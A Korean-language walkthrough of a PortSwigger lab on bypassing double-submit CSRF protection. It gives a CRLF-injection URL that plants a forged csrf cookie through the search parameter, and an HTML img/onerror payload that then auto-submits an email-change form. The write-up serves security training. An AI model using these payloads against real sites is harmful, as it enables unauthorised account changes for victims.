# 토큰이 쿠키에 그대로 복제된 CSRF

- 원문: [Lab](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-duplicated-in-cookie)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

토큰이 쿠키에 그대로 복제됨(double-submit). 쿠키를 심어 둘을 일치시킨다.

## 풀이

서버가 body의 `csrf` 파라미터를 `csrf` 쿠키와 "같은지"만 비교해 검증한다(double-submit). 두 값만 일치시키면 되므로 가짜 토큰을 양쪽에 심으면 통과한다.

1. 검색 기능이 검색어를 `Set-Cookie`에 반영하고 CSRF 방어가 없음을 확인한다.
2. 피해자에게 가짜 `csrf` 쿠키를 주입하는 URL:

```
/?search=test%0d%0aSet-Cookie:%20csrf=fake%3b%20SameSite=None
```

3. 이메일 변경 폼 익스플로잇을 만들되 CSRF 토큰 값을 `fake`로 둔다. 자동 제출 스크립트 대신 쿠키를 먼저 심고 폼을 제출:

```html
<img src="https://YOUR-LAB-ID.web-security-academy.net/?search=test%0d%0aSet-Cookie:%20csrf=fake%3b%20SameSite=None" onerror="document.forms[0].submit();"/>
```

4. 이메일을 내 것과 다르게 바꾼 뒤 저장하고 피해자에게 전달한다.

## 포인트

- "쿠키와 body 토큰이 같기만 하면 OK"인 double-submit 방식은, 공격자가 쿠키와 토큰을 모두 제어할 수 있으면 무력하다.
- 쿠키 제어는 CRLF 주입 가능한 검색 기능으로 얻는다.
